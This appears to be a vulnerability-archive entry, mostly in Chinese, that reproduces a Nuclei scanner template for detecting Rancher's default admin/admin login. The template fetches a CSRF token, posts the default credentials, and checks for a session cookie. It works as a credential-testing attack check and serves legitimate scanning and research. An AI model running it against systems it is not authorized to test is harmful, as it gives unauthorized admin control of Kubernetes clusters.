---
title: 'rancher-default-login: Rancher Default Login'
cve: ''
severity: 高危
type: ''
vendor: suse
product: Rancher
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/rancher/rancher-default-login.yaml
biupoc_url: https://poc.biu.life/ti/UGEJyQ4ujfBggZpxhBNA63EWR9nbRQInbBgBVxpnpdlg-XqazdT377u1qqcC7iH16DCp-cxI9YeW
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/rancher/rancher-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/rancher-default-login_25799
- https://ranchermanager.docs.rancher.com/how-to-guides/new-user-guides/authentication-permissions-and-global-configuration/authentication-config/create-local-users
- https://ranchermanager.docs.rancher.com/getting-started/installation-and-upgrade/resources/bootstrap-password
- https://www.reddit.com/r/rancher/comments/1ck9oc6/rancher_default_password/
- https://medium.com/nerd-for-tech/ensure-having-a-rancher-admin-4ee62cd066e1
- https://stackoverflow.com/questions/69768810/how-to-log-into-rancher-bootstrap-after-installing-using-helm
---

# rancher-default-login: Rancher Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/UGEJyQ4ujfBggZpxhBNA63EWR9nbRQInbBgBVxpnpdlg-XqazdT377u1qqcC7iH16DCp-cxI9YeW) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Rancher
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Rancher default admin credentials were discovered. Rancher is an open-source multi-cluster orchestration platform that lets operations teams deploy, manage and secure enterprise Kubernetes.

## PoC

```yaml
id: rancher-default-login

info:
  name: Rancher Default Login
  author: princechaddha
  severity: high
  description: Rancher default admin credentials were discovered. Rancher is an open-source multi-cluster orchestration platform that lets operations teams deploy, manage and secure enterprise Kubernetes.
  reference:
    - https://github.com/rancher/rancher
    - https://rancher.com/docs/rancher/v2.5/en/admin-settings/authentication/local/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 2
  tags: default-login,rancher,kubernetes,devops,cloud,vuln

http:
  - raw:
      - |
        GET /v3/settings/first-login HTTP/1.1
        Host: {{Hostname}}
        User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/94.0.4606.71 Safari/537.36
      - |
        POST /v3-public/localProviders/local?action=login HTTP/1.1
        Host: {{Hostname}}
        Cookie: CSRF={{csrf}}
        X-Api-Csrf: {{csrf}}
        Connection: close
        Content-Length: 136

        {"username":"{{username}}","password":"{{password}}","description":"UI Session","responseType":"cookie","labels":{"ui-session":"true"}}

    payloads:
      username:
        - admin
      password:
        - admin
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - 'R_SESS=token'
        part: header

    extractors:
      - type: regex
        name: csrf
        group: 1
        internal: true
        part: header
        regex:
          - 'Set-Cookie: CSRF=([a-z0-9]+)'
# digest: 4a0a004730450220798d38e6c19f604a61c403cac0a7910be7c027e81f47f9bacd660795c3f65f2e022100815e05aa599eaaac84a49df2d2ca7d3c5c5781daa3bc1861b37411b4f6ce9609:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_rancher-default-login-rancher-default-login.yaml`](../../pocs/2025/2025_rancher-default-login-rancher-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/rancher/rancher-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/rancher/rancher-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/rancher-default-login_25799
- https://ranchermanager.docs.rancher.com/how-to-guides/new-user-guides/authentication-permissions-and-global-configuration/authentication-config/create-local-users
- https://ranchermanager.docs.rancher.com/getting-started/installation-and-upgrade/resources/bootstrap-password
- https://www.reddit.com/r/rancher/comments/1ck9oc6/rancher_default_password/
- https://medium.com/nerd-for-tech/ensure-having-a-rancher-admin-4ee62cd066e1
- https://stackoverflow.com/questions/69768810/how-to-log-into-rancher-bootstrap-after-installing-using-helm
